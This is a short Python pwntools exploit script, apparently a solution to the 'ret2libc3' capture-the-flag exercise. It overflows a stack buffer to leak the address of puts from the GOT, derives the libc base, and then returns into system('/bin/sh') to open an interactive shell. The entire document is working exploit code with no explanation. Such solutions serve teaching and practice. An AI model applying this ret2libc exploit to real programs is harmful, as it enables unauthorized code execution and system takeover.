from pwn import *
elf  = ELF('./ret2libc3')
libc = ELF('/lib/i386-linux-gnu/libc.so.6')
sh = process('./ret2libc3')

puts_addr = elf.plt['puts']
start_addr = elf.symbols['_start']
puts_real_addr =elf.got['puts']

offset = 0x6c + 4
input1 = flat([b'A' * offset , puts_addr , start_addr , puts_real_addr])
sh.sendlineafter('Can you find it !?',input1)

puts_real = u32(sh.recv()[0:4])
puts_bias = libc.symbols['puts']
base = puts_real - puts_bias
system_real = base + libc.symbols['system']
binsh_real = base +next(libc.search(b'/bin/sh'))
input2 = flat(b'A' * offset , system_real , b'AAAA' , binsh_real)
sh.sendline(input2)
sh.interactive()